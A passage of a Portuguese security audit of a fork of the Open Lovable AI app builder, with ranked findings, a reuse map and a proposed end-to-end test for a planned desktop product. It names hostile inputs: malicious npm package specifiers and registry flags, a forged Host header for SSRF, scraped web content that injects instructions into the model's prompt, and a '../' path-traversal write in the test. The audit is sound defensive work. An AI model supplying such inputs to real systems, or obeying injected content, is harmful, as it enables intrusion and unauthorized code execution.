Evidência: validação de pacote é só `typeof === 'string'` e `trim()` (`install-packages:22-24`; `apply-ai-code-stream:432-437`). Nada impede `git+https://...`, `file:../..`, `http://host/pkg.tgz` ou flags (`--registry=...`) — Vercel passa como `args` (`vercel-provider.ts:276-286`), mais `NPM_FLAGS` do ambiente (`:271, 277-279`). Nenhum `--ignore-scripts`; `--legacy-peer-deps` ligado por padrão (`app.config.ts:139`).
Toca **T5, T19, T7**.

### HIGH

**H1 — Sem autenticação, sem limite e com CORS `*`: abuso de custo e DoS.**
`generate-ai-code-stream:1883` e `scrape-website:105` mandam `Access-Control-Allow-Origin: *`. Qualquer chamada a `apply-ai-code-stream` sem sandbox **cria** um sandbox pago (`:351-357`); `generate` consome a chave do LLM do servidor; rotas Firecrawl consomem créditos; `kill-sandbox`/`create-ai-sandbox-v2` derrubam a sessão alheia. Nenhum rate limit. Toca **L4, T16, T22**.

**H2 — SSRF/Host-header: o servidor posta para o host que o cliente declarar.**
`apply-ai-code-stream:457-461`: `const host = req.headers.get('host') ...; fetch(\`${protocol}://${host}/api/install-packages\`, {method:'POST', body:{packages, sandboxId}})`. Um `Host:` forjado faz o servidor enviar requisição para destino escolhido pelo atacante. Os self-fetch em `generate:202, 333, 976, 1021` usam `NEXT_PUBLIC_APP_URL` (vai para o bundle do cliente por ser `NEXT_PUBLIC_`). Toca **L3, T8**.

**H3 — Vazamento por log e por resposta de erro.**
Prompts completos (`generate:96`, `analyze-edit-intent:67, 103`), saída inteira do modelo em `process.stdout.write` (`generate:1406`), prévia da resposta (`apply-ai-code-stream:277`), resposta completa do Firecrawl (`scrape-screenshot:41, 67`; `extract-brand-styles:48`), comando executado (`run-command:26`), `error.stack` devolvido ao cliente (`create-ai-sandbox-v2:98`). Sem redação central. Arquivo gerado com segredo vai para o log. Toca **L4, T11, T20**.

**H4 — Injeção de prompt por conteúdo externo sem fronteira.**
`page.tsx:2978-2980` coloca `JSON.stringify(scrapeData)` no mesmo canal da instrução; `scrape-url-enhanced:89-96` concatena título/descrição/markdown remotos; `analyze-edit-intent:163` interpola o prompt do usuário entre aspas. Combinado com B2/C3 vira cadeia de execução. Toca **T7**.

**H5 — Regex fornecida pelo modelo executada no servidor (ReDoS).**
`lib/file-search-executor.ts:89` `new RegExp(pattern, 'i')` com `regexPatterns` vindos do `generateObject` (`analyze-edit-intent` schema `:35-60`) e aplicada a todas as linhas de todos os arquivos. Padrão catastrófico trava o event loop do processo inteiro. Toca **T16**.

**H6 — Framework desatualizado.**
Lock resolve `next` 15.4.3; o upstream já subiu para 15.5.27 (1.5). Não verifiquei advisories nesta auditoria (`npm audit` exige instalar/consultar rede) → `NOT_TESTED`. Por conhecimento prévio, houve advisories de 2025 para Next 15.x/React Server Components cujos intervalos parecem incluir 15.4.3 + React 19.1.0; confirmar com `npm audit` no ambiente autorizado. Toca **T19**.

### MEDIUM

**M1 — Nenhuma validação de entrada.** `zod` só valida a **saída** do modelo em `analyze-edit-intent:35-60, 126-128`. Nenhuma rota valida corpo, tamanho, tipo ou formato (`prompt`, `response`, `packages`, `url`, `command`). Toca **T16**.
**M2 — Whitelist de modelo só no cliente.** `generation/page.tsx:83` valida; o servidor aceita qualquer string (`generate:93`) e cai em Groq (`:1220-1223`). Toca **L4**.
**M3 — Sucesso falso em execução e saúde** (S2–S7). O agente/usuário é informado de sucesso que não ocorreu. Toca **T24** (decisão do agente sobre estado falso) e contradiz `M28` ("timeout não vira sucesso").
**M4 — Lógica de provedor triplicada e divergente** (`provider-manager.ts` sem uso; `generate:27-45`; `analyze-edit-intent:11-31`; 3c). Manutenção.
**M5 — Fluxos v1/v2 misturados.** UI usa `create-ai-sandbox-v2` (que só seta `activeSandboxProvider`) mas chama `get-sandbox-files` e `create-zip`, que exigem `global.activeSandbox` (v1). Em leitura, esses dois falham no fluxo atual (`get-sandbox-files:12-17`; `create-zip:9-14`). `NOT_TESTED`.
**M6 — Opções do AI SDK v4 com SDK v5** (`generate:1308, 1321`): limite de tokens e esforço de raciocínio provavelmente ignorados. `NOT_TESTED`.
**M7 — `.env.example` quebrado** (S17, S18).
**M8 — `stat -f %z` em Linux** (`get-sandbox-files:56-58`) — leitura de arquivos provavelmente nula. `NOT_TESTED`.
**M9 — Três lockfiles** (1.1): resolução não reprodutível. Toca **T19**.
**M10 — Saída de dados para terceiros sem declaração**: arquivo inteiro para `api.morphllm.com` (`morph-fast-apply.ts:44-51, 196-204`); URLs e conteúdo para Firecrawl; todo tráfego de LLM para `ai-gateway.vercel.sh` quando a chave existe (`provider-manager.ts:21-31`). Toca **L3, T21**.
**M11 — Preview com permissões largas e sem CSP.** `sandbox="allow-scripts allow-same-origin allow-forms allow-popups allow-modals"` (`page.tsx:1603`), `next.config.ts` sem cabeçalhos de segurança. Na web é cross-origin e o risco é contido; como modelo para o ARGON é errado (exige partição, sem preload, `window.open` negado). Toca **L6, T14**.

### LOW

**L1 — `innerHTML`/`dangerouslySetInnerHTML`** em animações com dados estáticos (`HeroFlame.tsx:23-24, 40, 53`; `effects/flame/*`) e em `components/ui/shadcn/tooltip.tsx:93` (`__html: props.description`) — uso com dado externo `NOT_TESTED`. `/builder` interpola URL em HTML (3a). Toca **T14** (baixo).
**L2 — Código morto e rotas órfãs publicadas** (S21, 1.4). Superfície de ataque sem dono.
**L3 — `LICENSE` sem titular** ("Copyright (c) 2024", `LICENSE:3`) e marca Firecrawl no front. Atribuição precisa constar em NOTICE do ARGON.
**L4 — `.cursor/mcp.json` versionado** apontando para `http://localhost:3684/mcp` — config de ferramenta de dev no repositório. Toca **T17** (baixo).
**L5 — Dependências declaradas e não usadas** (`@anthropic-ai/sdk`, `groq-sdk`, `cors`, `dotenv`) — superfície de supply chain sem benefício. Toca **T19**.

---

## 6. Mapa de reaproveitamento

Contagem: **REUSE_DIRECT 2 · MERGE_WITH_EXISTING_COMPONENT 1 · REUSE_WITH_ADAPTATION 8 · REFERENCE_ONLY 8 · REWRITE 11 · REJECT 8 · BLOCKED_BY_LICENSE 0 = 38 linhas.**

| # | Componente / arquivo(s) | O que faz | Classificação | Módulo ARGON | Justificativa | Esforço |
|---|---|---|---|---|---|---|
| 1 | `lib/utils.ts`, `utils/cn.ts` | `cn()` (clsx + tailwind-merge) | REUSE_DIRECT | M04 | genérico, sem I/O, MIT | P |
| 2 | `hooks/useDebouncedCallback.ts`, `hooks/useDebouncedEffect.ts` | debounce de React | REUSE_DIRECT | M03 | puro, sem dependência de Next | P |
| 3 | `components/ui/shadcn/*`, `components/ui/*.tsx` | primitivos Radix/shadcn | MERGE_WITH_EXISTING_COMPONENT | M04 | M04 já prevê `radix-ui`; fundir com o design system ARGON, tirar tokens Firecrawl, `next-themes` (`toast.tsx:3`) e o `__html` do tooltip (`:93`) | M |
| 4 | `lib/ai/provider-manager.ts` | resolve modelo → cliente AI SDK | REUSE_WITH_ADAPTATION | M15 (+M11/M12) | boa forma de catálogo por prefixo; trocar `process.env` por M17, tirar chave da cache key (`:53`), adicionar famílias locais/CLI | P |
| 5 | `lib/sandbox/types.ts` | contrato abstrato de sandbox | REUSE_WITH_ADAPTATION | M24 (`sandbox-contract`) / M27 | a interface (`runCommand/writeFile/readFile/listFiles/...`) é útil; trocar `runCommand(string)` por argv tipado, `writeFile` pelo broker, adicionar limites e cancelamento | P |
| 6 | `lib/context-selector.ts`, `lib/edit-intent-analyzer.ts`, `lib/edit-examples.ts` | seleção de arquivos de contexto para edição | REUSE_WITH_ADAPTATION | M10 | heurística aproveitável para montar contexto do agente; remover dependência de `global` | M |
| 7 | `lib/file-search-executor.ts` | executa plano de busca nos arquivos | REUSE_WITH_ADAPTATION | M10 | útil, mas a regex do modelo (`:89`) precisa virar busca literal ou motor linear com timeout (H5) | P |
| 8 | `app/api/analyze-edit-intent/route.ts` (schema `searchPlanSchema` + prompt) | plano de busca estruturado | REUSE_WITH_ADAPTATION | M10 | o schema zod é o único uso de saída estruturada; vira chamada interna do supervisor, não rota | P |
| 9 | `types/conversation.ts`, `types/file-manifest.ts`, `types/sandbox.ts` | tipos de conversa/manifesto | REUSE_WITH_ADAPTATION | M07 / M08 / M21 | base de tipos; `sandbox.ts` referencia objeto de nuvem | P |
| 10 | `components/app/generation/SidebarInput.tsx`, `SidebarQuickInput.tsx`, `components/HeroInput.tsx` | entrada de prompt/URL | REUSE_WITH_ADAPTATION | M03 | UI de chat; remover `next/navigation` e marca | M |
| 11 | `components/CodeApplicationProgress.tsx` | overlay de progresso | REUSE_WITH_ADAPTATION | M03 | componente puro (framer-motion); alimentar com eventos RPC | P |
| 12 | prompts de `generate-ai-code-stream/route.ts` (≈600–930, 1250–1305) | instruções de geração React/Tailwind | REFERENCE_ONLY | M10 / M20 | conhecimento útil, mas acoplado ao formato XML e a "nunca trunque"; vira skill/política, não código | M |
| 13 | parsers de tags `<file>/<package>/<command>` (`apply-ai-code-stream:150-262`, `generate:1568-1575`) | extrai arquivos do texto do modelo | REFERENCE_ONLY | M22 | só como fallback para modelo sem tool calling, **sem `<command>`** e com todo caminho passando por M23 | M |
| 14 | `lib/morph-fast-apply.ts` | edição rápida via Morph | REFERENCE_ONLY | M22 / M12 | `parseMorphEdits` é ideia útil; envio do arquivo inteiro a terceiro e escrita por heredoc são inaceitáveis | P |
| 15 | `lib/file-parser.ts` | imports/exports/componentes por regex | REFERENCE_ONLY | M30 | M30 precisa de AST real (mapa elemento→código); regex serve de lista de casos | M |
| 16 | `lib/build-validator.ts` | checa se o preview responde | REFERENCE_ONLY | M28 | ideia de probe; implementação usa `sleep` e `fetch` remoto; sem uso | P |
| 17 | `components/HMRErrorDetector.tsx` + rotas `monitor-vite-logs`, `report-vite-error`, `check-vite-errors`, `clear-vite-errors-cache` | detecção de erro do Vite | REWRITE | M29 | no Electron o erro vem do `console-message`/stdout do dev server supervisionado; o atual lê DOM cross-origin e greps em `/tmp` | M |
| 18 | template Vite de `e2b-provider.ts:238-391` / `vercel-provider.ts:325-…` | scaffold React+Vite+Tailwind | REFERENCE_ONLY | M08 (templates) | arquivos-base úteis; versões antigas (Vite 4, React 18) | P |
| 19 | `lib/sandbox/providers/e2b-provider.ts`, `vercel-provider.ts` | execução em nuvem | REJECT | — (M24 é local) | nuvem contraria "sandbox LOCAL fail-closed"; injeção por string (C2); sucesso falso (S2–S4) | — |
| 20 | `lib/sandbox/sandbox-manager.ts`, `lib/sandbox/factory.ts` | registro/criação de sandbox | REWRITE | M27 / M24 | singleton global, `terminateAll`, sem por-projeto (C1) | G |
| 21 | `app/api/generate-ai-code-stream/route.ts` | orquestra geração e SSE | REWRITE | M10 + M11–M14 + M06 | 1.808 linhas, globals, provedores duplicados, sem tool calling/cancelamento | G |
| 22 | `app/api/apply-ai-code-stream/route.ts`, `apply-ai-code/route.ts` | aplica resposta do modelo | REWRITE | M22 + M23 + M33 | é exatamente o que o broker substitui (B2, B3) | G |
| 23 | `app/api/run-command/route.ts`, `run-command-v2/route.ts` | executa comando arbitrário | REJECT | (M32/M24 via M22) | B1; nada a salvar | — |
| 24 | `app/api/install-packages(-v2)`, `detect-and-install-packages` | npm install | REWRITE | M22 + M24 + M26 | precisa `--ignore-scripts`, allowlist, aprovação com comando literal (T5) | M |
| 25 | `app/api/create-ai-sandbox(-v2)`, `kill-sandbox`, `restart-vite`, `sandbox-status`, `sandbox-logs` | ciclo de vida do ambiente | REWRITE | M27 | vira `PreviewSupervisor` local com job object, porta efêmera e probe triplo | G |
| 26 | `app/api/get-sandbox-files`, `create-zip` | listar/exportar arquivos | REWRITE | M08 | leitura local pelo jail; zip local; hoje quebrados no fluxo v2 (M5, M8) | P |
| 27 | `app/api/conversation-state/route.ts` | estado de conversa | REWRITE | M07 / M21 | global compartilhado (C1); vira store por projeto (SQLite) | P |
| 28 | `app/api/scrape-url-enhanced`, `scrape-screenshot`, `extract-brand-styles`, `search` | importação de site via Firecrawl | REWRITE | M38 (+M25, M17, M26) | recurso válido como adaptador externo opcional, com chave no cofre, egress declarado e conteúdo marcado como não-confiável | M |
| 29 | `app/api/scrape-website/route.ts` | scrape com mock | REJECT | — | sucesso simulado (3b), sem chamador | — |
| 30 | `app/generation/page.tsx` | tela inteira do builder | REWRITE | M03 | 3.844 linhas, `window.pendingPackages`, iframe; o layout chat ~400px + preview `flex-1` (`:3341-3343`) e o fluxo de estados servem de referência | G |
| 31 | `app/builder/page.tsx` | demo mock | REJECT | — | 3a | — |
| 32 | `app/page.tsx`, `app/landing.tsx`, `components/app/(home)/**`, `components/shared/{effects,header,pixi,logo-cloud,firecrawl-icon,...}`, `components/Firecrawl*.tsx`, `public/**` | landing e marketing Firecrawl | REJECT | — | marca de terceiro; pixi.js pesado; nada do domínio ARGON | — |
| 33 | `styles/**`, `tailwind.config.ts`, `colors.json` | tokens e CSS | REFERENCE_ONLY | M04 | escala tipográfica/utilidades podem inspirar; paleta é identidade Firecrawl | M |
| 34 | `components/SandboxPreview.tsx`, `components/shared/preview/*` | iframe de preview / stream por WebSocket | REFERENCE_ONLY | M27 | código morto; no Electron o preview é `WebContentsView` | P |
| 35 | `config/app.config.ts` | configuração | REWRITE | M09 | metade não é lida (S12); modelos hardcoded | P |
| 36 | `packages/create-open-lovable/**` | CLI de bootstrap | REJECT | (M44) | instalador do ARGON é desktop assinado | — |
| 37 | `components/shared/pylon.tsx` | chat de suporte de terceiro | REJECT | — | injeta script externo; viola T21 | — |
| 38 | `atoms/sheets.ts` (jotai) | estado de UI mobile | REJECT | — | estado vai para M07; jotai só para isto | — |

### 6.1 O que acontece com cada rota `app/api/*` dentro do Electron

Um renderer Electron com CSP estrita (M03 "CSP estrita"; carregado de `app://`/`file://` ou build estático) **não tem servidor Next**: rotas `app/api/*` são handlers de servidor Node; `output: 'export'` não as inclui, e as rotas daqui são `force-dynamic` (`generate:15`). As saídas possíveis são (i) subir `next start` num processo utilitário em `127.0.0.1` — reabre uma superfície HTTP local alcançável por qualquer página do navegador (B1/T10/T13), contra o modelo "renderer → preload → RPC"; ou (ii) portar cada lógica para serviços do processo main atrás de RPC tipado (M06). Recomendo (ii) para todas:

| Rota | No Electron | Destino |
|---|---|---|
| `generate-ai-code-stream` | deixa de existir; eventos via RPC/stream de IPC | M10 + M11–M14 (eventos M06) |
| `analyze-edit-intent` | função interna do supervisor | M10 |
| `apply-ai-code-stream`, `apply-ai-code` | substituídas pelas ferramentas do broker (`write_file`, `apply_patch`) | M22 → M23 → M33 |
| `run-command`, `run-command-v2` | removidas; terminal e `project_script` só via broker + sandbox + aprovação | M32 / M24 / M26 |
| `install-packages(-v2)`, `detect-and-install-packages` | ferramenta `install_dependency` com `--ignore-scripts` e aprovação | M22 + M24 + M26 |
| `create-ai-sandbox(-v2)`, `kill-sandbox`, `restart-vite`, `sandbox-status`, `sandbox-logs` | `PreviewSupervisor.start/stop/restart/status/logs` no main | M27 |
| `monitor-vite-logs`, `report-vite-error`, `check-vite-errors`, `clear-vite-errors-cache` | `ConsolePipe` do supervisor + `console-message` do `WebContentsView` | M29 |
| `get-sandbox-files` | leitura pelo jail | M08 / M23 |
| `create-zip` | exportação local com diálogo de salvar | M08 |
| `conversation-state` | store por projeto | M07 / M21 |
| `scrape-url-enhanced`, `scrape-screenshot`, `extract-brand-styles`, `search` | adaptador externo opcional no main, chave em M17, host em allowlist M25 | M38 |
| `scrape-website` | removida | — |

---

## 7. Diferenças Open Lovable × ARGON planejado

### 7.1 As 11 capacidades do MV-1 (`ARGON_PLANO_MASTER_V3.2_FINAL.txt:241-253`)

| # | Capacidade MV-1 | Existe no fork? | Lacuna | Tamanho |
|---|---|---|---|---|
| 1 | App Electron instalável em dev | Não (app web Next) | shell Electron, main/preload/renderer, empacotamento | G |
| 2 | Chat à esquerda (~30%) | Parcial — coluna `max-w-[400px]` (`page.tsx:3343`) | extrair do monólito, ligar a RPC, proporção ~30% | M |
| 3 | Preview real à direita (~70%) com `WebContentsView` | Parcial — iframe para URL de nuvem (`page.tsx:1597-1604`) | `WebContentsView` com partição, sem preload, permissões negadas | G |
| 4 | Um agente oficial autenticado (runtime delegado OU API) | Parcial — API com chave de env (4 famílias) | chave no cofre, homologação dos 12 testes, sem tool calling hoje | M |
| 5 | Uma API externa configurada e testável ("testar conexão") | Não — Firecrawl existe, mas sem "testar conexão"; `search` manda `Bearer undefined` | adaptador com teste de conexão e erro honesto | P |
| 6 | Criação e alteração de arquivos reais via broker | Não — escrita direta, sem jail (B3) | broker + jail + ferramentas tipadas | G |
| 7 | Execução do projeto (dev server supervisionado) | Não local — Vite remoto, prontidão por `sleep` | supervisor local com job object, porta efêmera, probe | G |
| 8 | Atualização automática do preview após salvar | Parcial — reload por `?t=` (E2B) / HMR (Vercel) | HMR local do Vite + reload confiável | P |
| 9 | Checkpoint antes de cada mutação | Não | M33 completo | G |
| 10 | Restauração de uma tarefa (desfazer) | Não | M33/M34 restore byte a byte | M |
| 11 | Teste real com Playwright provando o fluxo | Não — não há teste algum (1.2) | harness `_electron` + provedor determinístico | M |

### 7.2 Demais capacidades do plano

| Capacidade | Existe no fork? | Lacuna | Tamanho |
|---|---|---|---|
| Múltiplos provedores (30 alvos, 4 famílias) | 4 provedores de API + Gateway | local, CLI delegado, OAuth, homologação | G |
| Sandbox local fail-closed (perfis PARANOID/BALANCED/PERMISSIVE) | Não (só nuvem) | M24 inteiro | G |
| Egress guard (L3) | Não | M25 inteiro | G |
| Cofre de credenciais (L4) | Não (env) | M17 | M |
| Aprovação de ação sensível (M26) | Não | M26 | M |
| Isolamento por projeto (L5) | Não (global único) | M07/M08 por projeto | M |
| Git | Não | M35 | M |
| GitHub | Não | M36 | M |
| Supabase / backends | Não | M37/M38 | G |
| Deploy | Não (só implícito Vercel do próprio app) | M39 | G |
| Testes do projeto gerado | Não | M40 | M |
| MCP host | Não | M19 | G |
| Skills | Não | M20 | M |
| Memória | Parcial — histórico em memória volátil (C1) | M21 persistente | M |
| Orquestração multiagente | Não | M18 | G |
| Goal engine | Não | M45 | M |
| Edição visual / element mapper | Não (só parser regex de componentes) | M30 | G |
| Editor de código | Visualizador `react-syntax-highlighter` (`page.tsx:11, 1318…`) | editor editável M31 | M |
| Terminal | Não (rotas de comando inseguras) | M32 via M24 | M |
| Time-travel | Não | M34 | M |
| Diagnóstico (erro→arquivo em <2,5 s) | Parcial — grep em log/overlay | M29 | M |
| Importar site | Sim (Firecrawl) | adaptador seguro (M38+M25) | P |
| Importar projeto/repositório | Não | M08 | M |
| Anexos / voz | Não | M50 / M49 | M |
| Telemetria opt-in, updater, instalador, admin | Não | M42/M43/M44/M05 | G |
| i18n | Não (strings em inglês no código) | M03/M46 | M |
| Suíte de segurança (T1–T24) | Não | M48 | G |

---

## 8. Recomendação estrutural

### 8.1 As três opções

| | (A) Evoluir o Next.js por dentro e embrulhar em Electron | (B) Monorepo Electron novo dentro do fork (branch dedicada) | (C) Repositório de produto novo; Open Lovable só como upstream de referência |
|---|---|---|---|
| Custo inicial | baixo para "abrir uma janela"; alto para tudo depois | médio | médio (igual a B em código; + setup de repo/CI) |
| Custo total | **o maior**: reescrever 27 rotas por dentro do runtime errado, conviver com o monólito de 3.844 linhas e com globals | médio + custo contínuo de conviver com o legado e com merges do upstream que tocam arquivos que vocês apagaram | médio; nada de legado para arrastar |
| Risco técnico | alto: o padrão "renderer fala HTTP com servidor local" contradiz preload/RPC; tentação de manter `run-command`, `apply-*` | médio: a pasta antiga continua compilável e importável; um import cruzado reintroduz B1–B3 | baixo: só entra o que foi auditado (seção 6) |
| Risco de exposição | **alto**: o fork é **público** e está na rede de forks do upstream (`gh repo view` → `isFork:true, visibility:PUBLIC`); código de produto (licença T22, admin T23) fica público | **alto pelo mesmo motivo** — branch dedicada em fork público é pública | baixo: repositório privado desde o primeiro commit |
| Histórico preservado | todo | todo (e o novo cresce ao lado) | o dos arquivos migrados, se importados com `git filter-repo --path ...` (blame preservado); o resto fica no fork-referência |
| Threat model: broker | difícil — a escrita hoje está espalhada em 6 rotas + `morph-fast-apply` | possível, mas o legado continua oferecendo caminho alternativo | natural — o broker é o único caminho desde o início |
| Threat model: ferramentas sem rede | difícil — providers são nuvem por definição | possível | natural |
| Threat model: renderer sem Node | contraria (servidor Next local ou `nodeIntegration`) | atende | atende |
| Alinhamento ao plano | M03 prevê `react, vite`, não Next; plano proíbe scaffold antes da autorização (`ARGON_PROJECT_ARCHITECTURE.md` §8.7) | parcial | total (estrutura `apps/desktop`, `packages/*` do Plano §6) |

### 8.2 Recomendação: **(C) repositório de produto novo, privado, com o Open Lovable como upstream de referência**

Fundamentos, em ordem de peso:

1. **O que se aproveita é pequeno e periférico.** Pela seção 6, só 11 de 38 itens entram como código (2 diretos, 1 fusão, 8 com adaptação), somando poucos milhares de linhas (provider-manager, context-selector, tipos, primitivos shadcn, 3 componentes de UI). O núcleo — geração, aplicação, sandbox, preview, estado — é REWRITE ou REJECT. Um fork se justifica quando o núcleo é reaproveitado; aqui é o contrário.
2. **O núcleo do fork é o anti-padrão que o threat model proíbe**: escrita sem jail (B3), modelo com mãos (B2), comando por HTTP (B1), estado global (C1), sandbox de nuvem. Manter esse código no mesmo repositório (A ou B) deixa sempre um caminho que contorna o broker.
3. **Exposição**: o fork é público e preso à rede de forks; o ARGON terá validação de licença e back-office. Em A ou B, tudo que for commitado no fork nasce público.
4. **Licença limpa**: MIT permite copiar com atribuição; C resolve isso com um `NOTICE` listando os arquivos importados e o texto MIT original (o `LICENSE` do upstream não tem titular — registrar "Copyright (c) 2024 Firecrawl/contribuidores do open-lovable" como atribuição de boa-fé e marcar como pendente de confirmação).

Como executar C sem perder o que importa:
- importar só os 11 itens REUSE/MERGE com `git filter-repo --path lib/ai/provider-manager.ts --path lib/context-selector.ts ...` num clone descartável e fazer merge `--allow-unrelated-histories` no repositório novo (blame preservado);
- manter o fork como espelho de leitura (`upstream` só para `git fetch`), auditado a cada release do upstream para ideias, nunca para merge;
- o repositório novo nasce com `apps/desktop`, `packages/{broker-core,preview-core,runtime-contract,sandbox-contract,ui}` conforme Plano §6 — **somente após autorização de implementação**.

### 8.3 Contra-argumentos e o que me faria mudar de ideia

- **"B preserva todo o histórico e facilita puxar correções do upstream."** O upstream não tem correção que sirva ao núcleo do ARGON (os 2 commits pendentes são bump de Next). Correções futuras em `generate`/`apply` cairiam em código que o ARGON apaga. Ganho real: quase nulo.
- **"A entrega algo visível mais rápido."** Entrega uma janela, não o MV-1: os itens 6, 7, 9 e 10 do MV-1 não existem no fork em nenhuma forma reaproveitável.
- **Mudaria para (B)** se: (1) o repositório pudesse ser destacado da rede de forks e tornado privado (pedido ao suporte do GitHub — `NOT_TESTED`) **e** (2) a equipe exigisse rastrear o upstream por merge regularmente **e** (3) houvesse regra de CI que proíba import de `app/`/`lib/sandbox/` a partir de `apps/desktop` (ex.: `dependency-cruiser`), fechando o caminho alternativo ao broker.
- **Mudaria para (A)** só se o produto deixasse de ser desktop com sandbox local e virasse web multiusuário hospedado — hipótese contrária ao Plano V3.2.

---

## 9. Primeira fatia vertical comprovável

**Fluxo:** prompt → arquivo real via broker → dev server local → preview → checkpoint → desfazer.
Tudo abaixo é proposta; nada foi criado.

### 9.1 Passos e de onde vem cada peça

| Passo | Módulo | Do fork entra | Novo |
|---|---|---|---|
| 1. Criar projeto a partir de template React+Vite | M08 | arquivos-base de `e2b-provider.ts:248-388` (REFERENCE_ONLY; atualizar Vite/React) | pasta do projeto sob raiz do jail |
| 2. Chat envia prompt | M03 → M02 → M06 | `SidebarInput.tsx` adaptado; `CodeApplicationProgress.tsx`; `cn()` | preload expõe só `rpc.invoke('agent.run', ...)` |
| 3. Supervisor monta contexto e chama 1 provedor | M10, M11/M15, M17 | `provider-manager.ts` adaptado (chave do cofre); `context-selector.ts`/`file-search-executor.ts` só se a fatia incluir edição de arquivo existente (incluir: o critério do MV-1 pede "mudança de texto") | tool calling `write_file(path, content)` |
| 4. Broker recebe `write_file` | M22 → M23 → M33 | — | `safeRelativePath`, abertura por handle, checkpoint **antes** da escrita, gravação atômica (temp + rename) |
| 5. Dev server local | M27 + M24 (mínimo) | — | `spawn` do Vite com `listen(0)`, job object, prontidão por stdout **e** HTTP |
| 6. Preview | M27 (ViewRuntime) | — (o iframe do fork é REJECT) | `WebContentsView` com `partition: persist:argon-preview-<id>`, sem preload, `setWindowOpenHandler(deny)` |
| 7. Desfazer | M33 | — | `checkpoint.restore(id)` byte a byte; HMR reflete |

### 9.2 Teste Playwright que prova a fatia

Provedor **determinístico** (servidor local que devolve tool calls gravadas) para CI, mais uma variante marcada `@real-provider` que roda só com credencial. Esboço:

```ts
// tests/e2e/mv1-slice.spec.ts  (proposta, não criada)
import { test, expect, _electron as electron } from '@playwright/test';
import { readFile } from 'node:fs/promises';
import { createHash } from 'node:crypto';

test('prompt → broker → preview → checkpoint → desfazer', async () => {
  const app = await electron.launch({ args: ['.'], env: { ARGON_PROVIDER: 'replay', ARGON_REPLAY: 'fixtures/mv1.jsonl' } });
  const win = await app.firstWindow();
  await win.getByTestId('new-project-template-react').click();
  const projectDir = await win.getByTestId('project-path').innerText();

  await win.getByTestId('chat-input').fill('Crie uma página com o título "Olá ARGON"');
  await win.getByTestId('chat-send').click();
  await expect(win.getByTestId('broker-event').last()).toHaveAttribute('data-tool', 'write_file');
  await expect(win.getByTestId('checkpoint-count')).toHaveText('1');

  const preview = await previewPage(app);            // WebContentsView via CDP (ver 10)
  await expect(preview.getByRole('heading', { name: 'Olá ARGON' })).toBeVisible({ timeout: 15_000 });
  const v1 = sha(await readFile(`${projectDir}/src/App.jsx`));

  await win.getByTestId('chat-input').fill('Mude o título para "Tchau"');
  await win.getByTestId('chat-send').click();
  await expect(preview.getByRole('heading', { name: 'Tchau' })).toBeVisible();
  await expect(win.getByTestId('checkpoint-count')).toHaveText('2');

  await win.getByTestId('undo-last-task').click();
  await expect(preview.getByRole('heading', { name: 'Olá ARGON' })).toBeVisible();
  expect(sha(await readFile(`${projectDir}/src/App.jsx`))).toBe(v1);   // restore byte a byte

  // negativo: replay inclui write_file("../fora.txt") → broker recusa e registra
  await expect(win.getByTestId('broker-denied')).toContainText('path_outside_jail');
  await app.close();
});
const sha = (b: Buffer) => createHash('sha256').update(b).digest('hex');
```

Critério de aceite da fatia: o teste passa 3 vezes seguidas em máquina limpa; log do broker mostra 2 escritas + 1 recusa; nenhuma porta aberta além da do dev server da sessão.

---

## 10. O que NÃO foi verificado

1. **Nada foi executado.** Não rodei `npm install`, `next dev`, `next build`, `tsc`, `eslint` nem nenhum teste. Todo "funciona" deste documento é leitura de código (`NOT_TESTED` em runtime).
2. **CSRF prático (B1):** não testei se `request.json()` do Next 15.4.3 aceita `text/plain` sem erro, nem se o navegador entrega a requisição `no-cors` ao `localhost` (políticas de Private Network Access do Chromium podem bloquear em versões recentes).
3. **Path traversal real (B3):** não verifiquei se `E2B files.write` e `Vercel writeFiles` normalizam `..` do lado deles; o achado é sobre a ausência de controle no código do fork.
4. **Injeções C2:** não executei payloads no E2B/Vercel; a conclusão vem da montagem de string.
5. **Advisories de segurança das dependências (H6):** `npm audit`/OSV não consultados; a menção a advisories de Next/RSC de 2025 é conhecimento prévio a confirmar.
6. **Comportamento do AI SDK 5 com `maxTokens`/`experimental_providerMetadata` (M6).**
7. **`stat -f %z` no Linux dos sandboxes (M8)** e falha de `get-sandbox-files`/`create-zip` no fluxo v2 (M5).
8. **Árvore resolvida do pnpm e do bun:** só analisei licenças e versões no `package-lock.json`; os outros dois lockfiles podem resolver versões e licenças diferentes.
9. **Licenças de transitivas fora do lock npm**, assets em `public/` (imagens/fontes) e direitos sobre a marca Firecrawl — não avaliei titularidade de fontes e imagens.
10. **Leitura integral de `app/generation/page.tsx` (3.844 linhas), `generate-ai-code-stream` (1.808) e `apply-ai-code` (778):** li os trechos citados e busquei padrões; trechos não citados podem conter comportamento não descrito aqui.
11. **`components/ui/shadcn/tooltip.tsx:93`:** não rastreei se algum chamador passa `description` vindo de dado externo.
12. **Electron:** a afirmação de que Playwright alcança um `WebContentsView` via CDP (`previewPage`) é desenho, não verificada; pode exigir `--remote-debugging-port` e `chromium.connectOverCDP`.
13. **Visibilidade/destacamento do fork:** confirmei `PUBLIC` e `isFork:true` via `gh`; não verifiquei se o GitHub permite destacar este fork específico.
14. **Documentos ARGON:** li arquitetura, matriz de módulos (colunas citadas), threat model §1–2, preview engine §1–3 e Plano §5–8; não li os demais artefatos da pasta `auditoria/` (benchmark, homologação, matrizes de paridade etc.).
